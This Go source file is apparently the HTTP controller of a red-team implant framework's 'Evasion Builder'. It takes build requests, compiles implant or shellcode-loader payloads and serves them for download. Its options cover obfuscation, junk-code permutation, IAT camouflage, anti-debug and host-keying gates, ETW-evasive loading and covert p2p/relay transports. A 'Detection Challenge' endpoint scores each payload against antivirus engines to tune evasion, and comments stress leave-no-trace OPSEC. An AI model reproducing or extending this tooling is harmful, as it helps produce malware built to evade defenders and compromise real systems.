package main

// HTTP surface for the Evasion Builder live "Execute" build (see buildengine.go).
//
//	POST /api/evasion/build          → start a build job, returns {"job":"<id>"}
//	GET  /api/evasion/build/stream    → SSE: stage transitions + build-log lines
//	GET  /api/evasion/build/artifact  → download the built payload (once done)
//	GET  /api/evasion/build/scan      → score the built payload ("Detection Challenge")
//
// A build runs in a background goroutine; the controller keeps an in-memory job
// registry (no such helper existed before). Because a browser opens the SSE stream
// slightly AFTER the POST returns, every event is also buffered on the job and
// replayed to a late subscriber, so no early stage transition is lost.
//
// OPSEC: the streamed events live only in memory (never written to an audit/log
// file); the audit entry for a build records strategy/os/arch/mode only — never
// keys, PSK, or URLs. The `keypair` event (private key) is delivered solely to the
// operator's own loopback browser.

import (
	"context"
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net/http"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"time"

	"internal/sync-mesh/pkg/audit"
	"internal/sync-mesh/pkg/canary"
	"internal/sync-mesh/pkg/capset"
	"internal/sync-mesh/pkg/evasion"
	"internal/sync-mesh/pkg/safego"
	"internal/sync-mesh/pkg/scanengine"
)

// buildJob is one live build and its buffered event log.
type buildJob struct {
	id        string
	mu        sync.Mutex
	events    []buildEvent
	terminal  bool // a done/error event has been emitted
	failed    bool
	artifact  string // absolute path, set on success
	workDir   string // temp dir to clean on expiry
	createdAt time.Time
	cancel    context.CancelFunc

	// preMutateScan is the pipeline checkpoint scanPipelineStage captured right
	// before pkg/mutate overwrote the artifact in place (raw-host strategy,
	// Mutate requested — nil otherwise). handleBuildScan compares it against
	// the final artifact's own scan to report what the mutate stage actually
	// moved, instead of a caller having to run two builds by hand to find out.
	preMutateScan    *scanengine.Result
	preMutateConform *conformAxis
}

func (j *buildJob) emit(ev buildEvent) {
	j.mu.Lock()
	defer j.mu.Unlock()
	j.events = append(j.events, ev)
	switch ev.Type {
	case "done":
		j.terminal = true
		j.artifact = ev.Path
	case "error":
		j.terminal = true
		j.failed = true
	case "scan":
		if ev.Scan != nil && ev.Stage == stageCompile && j.preMutateScan == nil {
			j.preMutateScan = ev.Scan
			j.preMutateConform = ev.Conform
		}
	}
}

// snapshot returns events from idx onward plus the terminal flag.
func (j *buildJob) snapshot(idx int) ([]buildEvent, bool) {
	j.mu.Lock()
	defer j.mu.Unlock()
	if idx >= len(j.events) {
		return nil, j.terminal
	}
	out := make([]buildEvent, len(j.events)-idx)
	copy(out, j.events[idx:])
	return out, j.terminal
}

type buildRegistry struct {
	mu   sync.Mutex
	jobs map[string]*buildJob
}

var (
	buildJobs    = &buildRegistry{jobs: map[string]*buildJob{}}
	buildSweeper sync.Once
)

const buildJobTTL = 30 * time.Minute

func (r *buildRegistry) add(j *buildJob) {
	r.mu.Lock()
	r.jobs[j.id] = j
	r.mu.Unlock()
}

func (r *buildRegistry) get(id string) *buildJob {
	r.mu.Lock()
	defer r.mu.Unlock()
	return r.jobs[id]
}

// sweep drops jobs past their TTL and removes their temp workdirs (leave-no-trace;
// the payload is a deliberate artifact but is not kept indefinitely).
func (r *buildRegistry) sweep() {
	r.mu.Lock()
	defer r.mu.Unlock()
	for id, j := range r.jobs {
		if time.Since(j.createdAt) > buildJobTTL {
			if j.cancel != nil {
				j.cancel()
			}
			if j.workDir != "" {
				os.RemoveAll(j.workDir)
			}
			delete(r.jobs, id)
		}
	}
}

func newBuildID() string {
	var b [8]byte
	_, _ = rand.Read(b[:])
	return hex.EncodeToString(b[:])
}

// registerBuildHandlers wires the live-build endpoints onto the graph mux.
func registerBuildHandlers(mux *http.ServeMux) {
	buildSweeper.Do(func() {
		safego.Go("evasion-build-sweeper", func() {
			t := time.NewTicker(5 * time.Minute)
			defer t.Stop()
			for range t.C {
				buildJobs.sweep()
			}
		})
	})

	mux.HandleFunc("/api/evasion/build", handleBuildStart)
	mux.HandleFunc("/api/evasion/build/stream", handleBuildStream)
	mux.HandleFunc("/api/evasion/build/artifact", handleBuildArtifact)
	mux.HandleFunc("/api/evasion/build/scan", handleBuildScan)

	// PREFLIGHT: what this host can build, before anything is built. The rules
	// are pure (pkg/buildreq); the host probe is in buildpreflight.go.
	registerBuildPreflight(mux)

	// ENTRA: the offline half of the ROADtools PRT chain. The crypto is pure
	// (pkg/entra); the network steps are named and refused, with the reason.
	registerEntraHandlers(mux)

	// Passive burn-tripwire (V1 DNS / V2 HTTP) ingestion sink. The operator's own
	// authoritative zone / drop-sink relays observed token detonations here (loopback
	// only); the controller surfaces them on the same V5 path as a mesh self-trip.
	mux.HandleFunc("/api/canary/hit", handleCanaryHit)
}

// junkCodeOrDefault resolves the tri-state: absent means on, present means what
// it says. Mirrors kitgen's --no-junk-code opt-out so the two entry points to
// the same mechanism cannot disagree.
func (sr buildStartRequest) junkCodeOrDefault() bool {
	return sr.JunkCode == nil || *sr.JunkCode
}

// buildStartRequest is the POST body from the Evasion Builder "Execute" button.
type buildStartRequest struct {
	Profile        json.RawMessage `json:"profile"`
	GOOS           string          `json:"goos"`
	GOARCH         string          `json:"goarch"`
	Mode           string          `json:"mode"`
	Strategy       string          `json:"strategy"`
	PubKey         string          `json:"pubKey"`
	Garble         bool            `json:"garble"`
	GarbleLiterals bool            `json:"garbleLiterals"`
	CapSet         string          `json:"capset"`
	Caps           string          `json:"caps"`
	Mutate         bool            `json:"mutate"`
	MutateGoal     string          `json:"mutateGoal"`
	IATCamouflage  string          `json:"iatCamouflage"`
	// JunkCode is a POINTER so that an omitted field means ON rather than off.
	//
	// It was a plain bool, which gave every client that did not know about the
	// field a build with no control-flow permutation — measured at 59 of
	// 41,164,800 bytes of per-build difference, against 73% of .text with it.
	// The Builder UI always sends the field, so the UI was correct and
	// everything else silently was not. See junkCodeOrDefault.
	JunkCode *bool `json:"junkCode"`

	// Language is accepted so that asking for a core this controller cannot
	// build is REFUSED rather than silently answered with a Go one. Go's
	// decoder drops unknown keys, so without this field {"language":"rust"}
	// returned a job id and a Go artefact — a silent downgrade in the one place
	// an operator cannot see it, since the bytes look like what they asked for.
	// "" and "go" are the Go path; see validateLanguage.
	Language string `json:"language"`

	// RustTarget is the rustup triple a Rust build compiles for, required when
	// Language is "rust". The Rust path's requirements are per-TARGET, which
	// nothing else here is — see pkg/buildreq/rust.go, whose table this names a
	// row of.
	RustTarget string `json:"rust_target"`
	// staged
	PayloadURL string `json:"payloadURL"`
	KeyURL     string `json:"keyURL"`
	Argv0      string `json:"argv0"`
	// nim-loader
	LoaderDisguise string `json:"loaderDisguise"`
	// shellcode (in-tree loader/sc wrap). ShellcodeB64 is the raw shellcode, base64'd
	// by the browser (FileReader); decoded to a temp file and NEVER logged/audited.
	// The gate* fields drive loader/sc/gates.nim (environmental keying) — secret-free
	// except GateHostname/GateUsername/ProcName, which are target-lock values the
	// loader auto-obfuscates (never logged; see runShellcodeLoader).
	Technique           string `json:"technique"`
	Format              string `json:"format"`
	ShellcodeB64        string `json:"shellcodeB64"`
	GateTpm             bool   `json:"gateTpm"`
	GateDomainJoined    bool   `json:"gateDomainJoined"`
	GateMinRamMb        int    `json:"gateMinRamMb"`
	GateMinCpus         int    `json:"gateMinCpus"`
	GateAbortIfDebugged bool   `json:"gateAbortIfDebugged"`
	GateHostname        string `json:"gateHostname"`
	GateUsername        string `json:"gateUsername"`
	ProcName            string `json:"procName"`
	// ProxyLoad / ProxyCallback: clean-stack (ETW-TI) RX flip for the pool_direct
	// technique (loader/sc/proxyload.nim). Secret-free; no-op for other techniques.
	ProxyLoad     bool   `json:"proxyLoad"`
	ProxyCallback string `json:"proxyCallback"`
	// canary (burn tripwires). Assembled server-side into buildtag.CanaryTokensB64;
	// the out-of-scope check reuses the posted profile's keying. Secret-free.
	Canary *canary.BuildSpec `json:"canary"`
	// transport: which p2p transport the rascal uses. "" or "tcp" for the default
	// TCP transport, "ws" for WebSocket, "both", "ovl" for the overlay-only
	// (Ratatoskr) transport, "ovl+tcp" for overlay+TCP bridging, "rly" for the
	// relay-only (Gjallarhorn) transport and "rly+tcp" for relay+TCP bridging.
	// An unknown value is rejected with HTTP 400.
	Transport string `json:"transport"`
	OvlPeers  string `json:"ovlPeers"`  // comma-separated overlay peer URIs to bake
	OvlListen string `json:"ovlListen"` // overlay listen URI to bake
	OvlAllow  string `json:"ovlAllow"`  // overlay allowed-key list to bake
	// The five relay settings, handed to kitgen as --rly-* flags. All
	// secret-free: the relay's own credential is fetched at runtime and the
	// group password is derived from the PSK, so neither is ever a build
	// input. kitgen owns every rule about them (the two enums, the burst-only
	// idle window, the lint) and the controller validates none of them here —
	// one resolver, same as the capability profile.
	//
	// rlyHost SHOULD BE EMPTY. Empty means the host the build was compiled
	// with, and that hostname is the strongest YARA material this transport
	// produces: it is why the capability sits behind a build tag, and a value
	// here writes it back into the artefact. kitgen's lint warns.
	RlyHost     string `json:"rlyHost"`
	RlyLifetime string `json:"rlyLifetime"` // burst | persistent
	RlyIdle     string `json:"rlyIdle"`     // Go duration; burst only
	RlySignal   string `json:"rlySignal"`   // mesh | site | poll | log
	RlyAnytime  bool   `json:"rlyAnytime"`  // drop the continuous work-hours gate (hub only)
}

// validateTransport answers the handler's transport question: nil for a value
// the rascal carries, and for anything else the message the 400 prints. An
// unknown value is refused rather than coerced, because the rascal would refuse
// it at startup anyway and a kit that silently runs on the wrong transport is
// worse than a build that will not start (same rationale as mutateGoal).
// The valid set is pkg/evasion's, which is also the rascal's — one list, so the
// API cannot drift from what a kit can actually be built for.
//
// It is a FUNCTION rather than six lines inline so the accept half can be
// tested without starting a build: nothing between here and the job launch
// rejects an otherwise-default body, so a test that posted a valid transport to
// handleBuildStart would fork a real build pipeline, leak its workspace and add
// an unswept entry to the global job registry. The reject half is still proved
// through the handler (TestBuildStart_RejectsAnUnknownTransport), which is what
// shows this is wired in and not merely present.
func validateTransport(transport string) error {
	if transport == "" {
		return nil // the rascal's own default (tcp)
	}
	for _, t := range evasion.KnownTransports() {
		if transport == t {
			return nil
		}
	}
	return fmt.Errorf("unknown transport %s (valid: %s)",
		transport, strings.Join(evasion.KnownTransports(), " | "))
}

// validateLanguage accepts the two languages this controller can build, and
// nothing else.
//
// THE GATE IS OPEN NOW, and the history is worth keeping because it is the whole
// argument for how it was built. It refused `rust` for as long as
// `controller/buildengine.go` had no branch for one — with the reason that
// "preflight would promise a Rust plan and the build would hand back a GO
// artefact under a Rust name". The refusal was the only safe answer while
// nothing routed.
//
// It also explained itself, for three days, with a fact that had expired: "this
// repository carries no rust source" stopped being true when milestone 4 landed
// and `core-rs/` appeared. Corrected 2026-11-27 before the gate opened, and the
// correction is why the handoff worked: the test that held the message to the
// tree failed the moment the engine gained a rust branch, and said to flip this.
//
// WHAT REPLACES THE GATE is `buildPathFor`, which keys on the language BEFORE
// the strategy. The downgrade this function used to prevent by refusing is now
// prevented by routing, and TestARustRequestNeverFallsThroughToTheGoPath drives
// every strategy — including an unknown one — to prove the `default:` cannot
// quietly build Go.
func validateLanguage(lang string) error {
	switch lang {
	case "", "go", "rust":
		return nil
	default:
		return fmt.Errorf("unknown language %s (go | rust)", lang)
	}
}

func handleBuildStart(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, `{"error":"POST only"}`, 405)
		return
	}
	// THE BODY IS BOUNDED. It carries `shellcodeB64` (an arbitrarily large
	// base64 blob the browser produced with FileReader) and `profile` as raw
	// JSON, and it used to be handed straight to json.Decoder with no limit —
	// so one request could make the controller allocate until the host swapped.
	// 64 MiB is far above any real request (the largest field is a shellcode
	// file, measured in kilobytes) and far below a problem.
	r.Body = http.MaxBytesReader(w, r.Body, maxBuildRequestBody)
	var sr buildStartRequest
	if err := json.NewDecoder(r.Body).Decode(&sr); err != nil {
		// A 400, NOT A 200 WITH AN ERROR FIELD. Every other refusal in this
		// handler goes through writeErr with a status; this one answered 200 OK
		// and put the failure in the body, so any client that checks the HTTP
		// status — curl -f, a fetch() that branches on res.ok, a proxy — read a
		// malformed request as a successful one.
		writeErr(w, http.StatusBadRequest, "decode: "+err.Error())
		return
	}
	if sr.GOOS == "" {
		sr.GOOS = "linux"
	}
	if sr.GOARCH == "" {
		sr.GOARCH = "amd64"
	}
	if sr.Mode == "" {
		sr.Mode = modeStagelessName
	}
	if sr.Strategy == "" {
		sr.Strategy = "host-kitgen"
	}

	// Mutation goal: the two goals disagree per field, so an unknown value is a
	// 400 rather than a silent fall-back to the historical one. A caller who
	// asked for conformity and got fingerprint-removal would receive bytes with
	// the opposite properties and no indication of it.
	switch sr.MutateGoal {
	case "", "fingerprint", "conform":
	default:
		writeErr(w, http.StatusBadRequest,
			"unknown mutateGoal "+sr.MutateGoal+" (fingerprint | conform)")
		return
	}

	// Language: refused at the door, for the same reason as mutateGoal above.
	if lerr := validateLanguage(sr.Language); lerr != nil {
		writeErr(w, http.StatusBadRequest, lerr.Error())
		return
	}

	// Transport: an unknown value is a 400 (validateTransport carries the why).
	if terr := validateTransport(sr.Transport); terr != nil {
		writeErr(w, http.StatusBadRequest, terr.Error())
		return
	}

	// IAT camouflage size: a count, "off", or empty for the measured default.
	// Rejected rather than coerced, for the same reason as mutateGoal — a build
	// that silently skipped the camouflage would be measured as if it had it.
	if sr.IATCamouflage != "" && sr.IATCamouflage != "auto" {
		switch sr.IATCamouflage {
		case "off", "none", "0":
		default:
			if n, cerr := strconv.Atoi(sr.IATCamouflage); cerr != nil || n < 0 {
				writeErr(w, http.StatusBadRequest,
					"iatCamouflage must be a count, \"off\", or empty: "+sr.IATCamouflage)
				return
			}
		}
	}

	// Capability profile (pkg/capset): resolve the posted name (or explicit caps
	// list) into negative build tags + the short Caps stamp. An unknown value is a
	// 400, never a silent fall-back to a full implant.
	capName, capTags, capsStamp, cerr := resolveCapSelection(sr.CapSet, sr.Caps)
	if cerr != nil {
		writeErr(w, http.StatusBadRequest, cerr.Error())
		return
	}

	req := &buildRequest{
		GOOS:                sr.GOOS,
		GOARCH:              sr.GOARCH,
		Mode:                sr.Mode,
		Engagement:          getActiveEngagement(),
		Language:            sr.Language,
		RustTarget:          sr.RustTarget,
		Strategy:            sr.Strategy,
		PubKey:              sr.PubKey,
		Garble:              sr.Garble,
		GarbleLiterals:      sr.GarbleLiterals,
		CapSet:              capName,
		CapTags:             capTags,
		Caps:                capsStamp,
		Mutate:              sr.Mutate,
		MutateGoal:          sr.MutateGoal,
		IATCamouflage:       sr.IATCamouflage,
		JunkCode:            sr.junkCodeOrDefault(),
		PayloadURL:          strings.TrimSpace(sr.PayloadURL),
		KeyURL:              strings.TrimSpace(sr.KeyURL),
		Argv0:               strings.TrimSpace(sr.Argv0),
		LoaderDisguise:      strings.TrimSpace(sr.LoaderDisguise),
		Technique:           strings.TrimSpace(sr.Technique),
		Format:              strings.TrimSpace(sr.Format),
		GateTpm:             sr.GateTpm,
		GateDomainJoined:    sr.GateDomainJoined,
		GateMinRamMb:        sr.GateMinRamMb,
		GateMinCpus:         sr.GateMinCpus,
		GateAbortIfDebugged: sr.GateAbortIfDebugged,
		GateHostname:        strings.TrimSpace(sr.GateHostname),
		GateUsername:        strings.TrimSpace(sr.GateUsername),
		ProcName:            strings.TrimSpace(sr.ProcName),
		ProxyLoad:           sr.ProxyLoad,
		ProxyCallback:       strings.TrimSpace(sr.ProxyCallback),
		Transport:           strings.TrimSpace(sr.Transport),
		OvlPeers:            strings.TrimSpace(sr.OvlPeers),
		OvlListen:           strings.TrimSpace(sr.OvlListen),
		OvlAllow:            strings.TrimSpace(sr.OvlAllow),
		RlyHost:             strings.TrimSpace(sr.RlyHost),
		RlyLifetime:         strings.TrimSpace(sr.RlyLifetime),
		RlyIdle:             strings.TrimSpace(sr.RlyIdle),
		RlySignal:           strings.TrimSpace(sr.RlySignal),
		RlyAnytime:          sr.RlyAnytime,
	}

	// Decode + re-encode the profile to canonical YAML for kitgen --profile.
	// canaryKeying carries the profile's keying so an out-of-scope canary reuses it.
	var canaryKeying *evasion.KeyingConfig
	if len(sr.Profile) > 0 && sr.Mode != modeStagedName {
		var prof evasion.Profile
		if err := json.Unmarshal(sr.Profile, &prof); err != nil {
			writeJSON(w, map[string]string{"error": "profile decode: " + err.Error()})
			return
		}
		yamlBytes, err := prof.EncodeYAML()
		if err != nil {
			writeJSON(w, map[string]string{"error": "profile encode: " + err.Error()})
			return
		}
		req.ProfileYAML = yamlBytes
		k := prof.Keying
		canaryKeying = &k
	}

	// Assemble burn tripwires (canary) from the posted spec. Only for the full rascal
	// (staged carries no rascal config). Secret-free; the build id is surfaced to the
	// operator's own browser via a build-log line emitted by the engine.
	if sr.Canary != nil && sr.Mode != modeStagedName {
		buildID, mErr := canary.MintBuildID()
		if mErr != nil {
			writeJSON(w, map[string]string{"error": "canary: " + mErr.Error()})
			return
		}
		canCfg, cErr := sr.Canary.Assemble(buildID, canaryKeying)
		if cErr != nil {
			writeJSON(w, map[string]string{"error": "canary: " + cErr.Error()})
			return
		}
		if canCfg.Enabled() {
			b64, eErr := canCfg.EncodeB64()
			if eErr != nil {
				writeJSON(w, map[string]string{"error": "canary encode: " + eErr.Error()})
				return
			}
			req.CanaryB64 = b64
		}
	}

	workDir, err := os.MkdirTemp("", "rd-evasion-build-*")
	if err != nil {
		writeJSON(w, map[string]string{"error": "workspace: " + err.Error()})
		return
	}

	// shellcode mode: decode the posted shellcode into a temp file in the workDir
	// (swept with the job). The bytes are NEVER logged or audited.
	if req.Mode == modeShellcodeName && strings.TrimSpace(sr.ShellcodeB64) != "" {
		raw, derr := base64.StdEncoding.DecodeString(strings.TrimSpace(sr.ShellcodeB64))
		if derr != nil {
			os.RemoveAll(workDir)
			writeJSON(w, map[string]string{"error": "shellcode decode: " + derr.Error()})
			return
		}
		scPath := filepath.Join(workDir, "shellcode.bin")
		if werr := os.WriteFile(scPath, raw, 0o600); werr != nil {
			os.RemoveAll(workDir)
			writeJSON(w, map[string]string{"error": "shellcode write: " + werr.Error()})
			return
		}
		req.ShellcodePath = scPath
	}

	ctx, cancel := context.WithCancel(context.Background())
	job := &buildJob{id: newBuildID(), workDir: workDir, createdAt: time.Now(), cancel: cancel}
	buildJobs.add(job)

	// Audit the build request — strategy/os/arch/mode/language only, never
	// secrets.
	//
	// `language` AND `rust_target` TRAVEL TOO, because they are what decides
	// what gets built. Without them a Rust core for aarch64 was recorded as
	// `strategy=host-kitgen os=linux arch=amd64 mode=stageless` — a description
	// of an artefact that was never built, in the log an operator reaches for
	// when they need to know what they shipped. Found by review 2026-11-27.
	if auditLog != nil {
		auditLog.Log(audit.EventExternalTool, "", "evasion-build",
			fmt.Sprintf("strategy=%s os=%s arch=%s mode=%s garble=%t language=%s rust_target=%s", req.Strategy, req.GOOS, req.GOARCH, req.Mode, req.Garble, orGo(req.Language), req.RustTarget))
	}

	safego.GoOnce("evasion-build-"+job.id, func() {
		defer cancel()
		_, err := runBuild(ctx, req, workDir, job.emit)
		if err != nil {
			job.emit(buildEvent{Type: "error", Detail: err.Error()})
		}
	})

	writeJSON(w, map[string]string{"job": job.id})
}

func handleBuildStream(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		writeErr(w, http.StatusMethodNotAllowed, "GET only")
		return
	}
	id := r.URL.Query().Get("job")
	job := buildJobs.get(id)
	if job == nil {
		http.Error(w, `{"error":"unknown job"}`, 404)
		return
	}
	flusher, ok := w.(http.Flusher)
	if !ok {
		http.Error(w, `{"error":"streaming unsupported"}`, 500)
		return
	}
	w.Header().Set("Content-Type", "text/event-stream")
	w.Header().Set("Cache-Control", "no-cache")
	w.Header().Set("Connection", "keep-alive")

	idx := 0
	for {
		evs, terminal := job.snapshot(idx)
		for _, ev := range evs {
			b, _ := json.Marshal(ev)
			fmt.Fprintf(w, "data: %s\n\n", b)
		}
		idx += len(evs)
		flusher.Flush()
		if terminal && len(evs) == 0 {
			// terminal reached and the buffer is fully drained.
			return
		}
		select {
		case <-r.Context().Done():
			return
		case <-time.After(120 * time.Millisecond):
		}
	}
}

func handleBuildArtifact(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet && r.Method != http.MethodHead {
		writeErr(w, http.StatusMethodNotAllowed, "GET only")
		return
	}
	id := r.URL.Query().Get("job")
	job := buildJobs.get(id)
	if job == nil {
		http.Error(w, `{"error":"unknown job"}`, 404)
		return
	}
	job.mu.Lock()
	art, terminal, failed := job.artifact, job.terminal, job.failed
	job.mu.Unlock()
	if !terminal || failed || art == "" {
		http.Error(w, `{"error":"build not finished or produced no artifact"}`, 409)
		return
	}
	f, err := os.Open(art)
	if err != nil {
		http.Error(w, `{"error":"artifact missing"}`, 410)
		return
	}
	defer f.Close()
	name := filepath.Base(art)
	w.Header().Set("Content-Type", "application/octet-stream")
	w.Header().Set("Content-Disposition", "attachment; filename=\""+name+"\"")
	http.ServeContent(w, r, name, time.Now(), f)
}

// maxChallengeArtifact bounds what the "Detection Challenge" will read from disk.
// A payload build produces a binary of a few MiB; this is generous headroom and
// still refuses to hand an arbitrarily large file to the scanner.
const maxChallengeArtifact = 256 << 20 // 256 MiB

// maxBuildRequestBody bounds the POST body of a build request. The biggest real
// field is a base64'd shellcode file (kilobytes); anything near this ceiling is a
// mistake or an attempt to exhaust the controller's heap, and either deserves a
// 413 rather than an allocation.
const maxBuildRequestBody = 64 << 20 // 64 MiB

// handleBuildScan is the Evasion Builder's "Detection Challenge": it scores a
// finished build's artifact with pkg/scanengine's BUILT-IN scanner and returns the
// result as JSON for the pipeline's scorecard.
//
// WHICH ENGINE, AND WHY. The built-in scanner is pure Go and runs on the
// controller host (macOS or Windows), so the challenge works wherever the console
// does. The same package can also drive a third-party vendor *Engine, but that
// binds a Windows-only DLL — wiring it here would make the panel silently absent
// on every non-Windows controller, so this panel is deliberately the built-in
// analyser and it SAYS SO on screen. Its Result.Score is an explained sum of named
// findings, which is a different number from the vendor model's and is not
// comparable to it. Drive cmd/scanengine with -engine <dll> for the vendor score.
//
// A FOUR-AXIS SCORECARD, WHEN THE AXES ARE AVAILABLE
// (docs/OBFUSCATION_PIPELINE_BLUEPRINT.md §3):
//
//  1. "result" — the built-in score + named findings (always present).
//  2. "result.goFingerprint" — the Go-toolchain marker report, informational only,
//     never scored (see Options.IncludeGoFingerprint's own doc comment).
//  3. "conform" — population-distance from pkg/conform: how many structural
//     properties of this artifact NO member of a reference population shares.
//     Honestly absent (an "unavailable" reason, not a silent gap) when the
//     controller host has no local population matching the artifact's own
//     container format — see conformpop.go's doc comment and
//     $RD_CONFORM_POPULATION.
//  4. "vendor" — OPT-IN, only when the request carries ?engine=<path to an
//     operator-supplied DLL>. Never required, never run unless asked, and the
//     caller gets an honest error (most commonly ErrUnsupported off Windows)
//     rather than a silently absent field.
//
// If this build ran pkg/mutate in-process (raw-host strategy + the Mutate flag),
// scanPipelineStage already captured axes 1-3 right before mutate overwrote the
// artifact (buildengine.go); those are attached as "pipeline.preMutate" /
// "pipeline.preMutateConform" alongside the just-computed final point and their
// scanengine.CompareResults diff as "pipeline.delta". This is
// docs/GO_RUNTIME_FINGERPRINTS.md §3's by-hand table, produced automatically for
// every build that has two points to compare. When no pre-mutate point exists
// (mutate did not run, or a non-raw-host strategy built it), "pipeline" is
// entirely absent — additive, not a breaking change to this endpoint's shape.
//
// OPSEC. The artifact is the operator's own build; the scan runs in-process and the
// result is returned only to the requesting (loopback) browser. Nothing is written
// to the audit log: findings and extracted indicators can quote target-lock strings
// baked into the payload, and those stay in the response rather than a log file.
func handleBuildScan(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost && r.Method != http.MethodGet {
		writeErr(w, http.StatusMethodNotAllowed, "GET or POST only")
		return
	}
	// THE ONE PARAMETER THAT LOADS CODE IS FENCED OFF FROM FOREIGN PAGES.
	//
	// `engine` is a filesystem path and scanengine.Open LOADS it as a library on
	// Windows. The console binds loopback only and a job id is 64 random bits,
	// and that id is what has actually been keeping this out of reach — but an
	// id is an identifier, not a secret: it travels in URLs, in the SSE stream
	// and in anything that logs a request line.
	//
	// REQUIRING POST WOULD BE THEATRE, which is worth writing down because it
	// was the first thing tried here. A cross-origin POST only preflights
	// because of its Content-Type; a plain `<form method="POST">` to this URL
	// does not preflight at all, and the path rides in the query string either
	// way. The method is not what a foreign page lacks.
	//
	// Sec-Fetch-Site IS. The browser sets it on every request and script cannot
	// override it: `same-origin` for the console's own page, `cross-site` for
	// anyone else's. A non-browser caller (an operator with curl, this package's
	// tests) sends no Sec-Fetch-* header at all, so out-of-band use of the axis
	// keeps working — only a page that is not ours is refused.
	if enginePath := strings.TrimSpace(r.URL.Query().Get("engine")); enginePath != "" {
		if site := r.Header.Get("Sec-Fetch-Site"); site == "cross-site" || site == "same-site" {
			writeErr(w, http.StatusForbidden,
				"the vendor-engine axis loads an operator-named library and is refused to a cross-origin request")
			return
		}
	}
	id := r.URL.Query().Get("job")
	job := buildJobs.get(id)
	if job == nil {
		writeErr(w, http.StatusNotFound, "unknown job")
		return
	}
	job.mu.Lock()
	art, terminal, failed, preMutate, preMutateConform := job.artifact, job.terminal, job.failed, job.preMutateScan, job.preMutateConform
	job.mu.Unlock()
	if !terminal || failed || art == "" {
		writeErr(w, http.StatusConflict, "build not finished or produced no artifact")
		return
	}
	fi, err := os.Stat(art)
	if err != nil {
		writeErr(w, http.StatusGone, "artifact missing")
		return
	}
	if fi.IsDir() {
		writeErr(w, http.StatusConflict, "artifact is not a file")
		return
	}
	if fi.Size() > maxChallengeArtifact {
		writeErr(w, http.StatusRequestEntityTooLarge, "artifact too large to scan")
		return
	}
	data, err := os.ReadFile(art)
	if err != nil {
		writeErr(w, http.StatusInternalServerError, "read artifact: "+err.Error())
		return
	}
	sc := scanengine.NewBuiltin()
	res, err := sc.Scan(data, scanengine.Options{IncludeGoFingerprint: true})
	if err != nil {
		writeErr(w, http.StatusInternalServerError, "scan: "+err.Error())
		return
	}
	// The engine is handed bytes and never sees a name, so the caller stamps it.
	res.File = filepath.Base(art)
	conformResult := computeConformAxis(data)

	out := map[string]any{
		"job":      job.id,
		"artifact": filepath.Base(art),
		"engine":   sc.Info(),
		"result":   res,
		"conform":  conformResult,
	}
	if preMutate != nil {
		delta := scanengine.CompareResults(*preMutate, res)
		out["pipeline"] = map[string]any{
			"preMutate":        preMutate,
			"preMutateConform": preMutateConform,
			"final":            res,
			"finalConform":     conformResult,
			"delta":            delta,
		}
	}

	// Axis 4: OPT-IN, operator-supplied vendor engine. Only Windows can open
	// one at all (scanengine.Open returns ErrUnsupported elsewhere); either
	// way the caller gets a stated result rather than a quietly absent field.
	if enginePath := strings.TrimSpace(r.URL.Query().Get("engine")); enginePath != "" {
		out["vendor"] = scanWithVendorEngine(enginePath, data, filepath.Base(art))
	}

	writeJSON(w, out)
}

// scanWithVendorEngine drives Phase E of docs/OBFUSCATION_PIPELINE_BLUEPRINT.md:
// an operator-supplied vendor DLL, scored once alongside the built-in axes.
// Nothing here ships such an engine, names one, or makes it required — see
// pkg/scanengine's own package doc for the full constraint set this binding
// works under. A failure (wrong platform, bad path, engine init error) is
// returned as an honest "error" field, not a silently missing "vendor" key:
// the caller asked for this axis and is owed a reason when it could not run.
func scanWithVendorEngine(enginePath string, data []byte, filename string) map[string]any {
	eng, err := scanengine.Open(enginePath)
	if err != nil {
		return map[string]any{"error": err.Error()}
	}
	defer eng.Close()
	res, err := eng.Scan(data, scanengine.Options{})
	if err != nil {
		return map[string]any{"error": "scan: " + err.Error(), "engine": eng.Info()}
	}
	res.File = filename
	return map[string]any{"engine": eng.Info(), "result": res}
}

// resolveCapSelection turns the Evasion Builder's capability choice into the
// profile name, the negative build tags and the Caps stamp. An explicit caps list
// wins over a named profile and reports as "custom"; empty input means a full
// build (no tags, no stamp) so the default behaviour is unchanged.
func resolveCapSelection(capSet, caps string) (name string, tags []string, stamp string, err error) {
	capSet = strings.TrimSpace(capSet)
	caps = strings.TrimSpace(caps)
	if caps != "" {
		tags, stamp, err = capset.ResolveCaps(caps)
		return "custom", tags, stamp, err
	}
	if capSet == "" || capSet == "full" {
		return "full", nil, "", nil
	}
	tags, stamp, err = capset.ResolveProfile(capSet)
	return capSet, tags, stamp, err
}

// orGo renders an empty language as the one it means.
//
// The field is optional and "" IS "go" everywhere else in this package
// (validateLanguage, buildPathFor); an audit line reading `language=` with
// nothing after it would make a reader wonder whether the field was dropped.
func orGo(lang string) string {
	if strings.TrimSpace(lang) == "" {
		return "go"
	}
	return lang
}
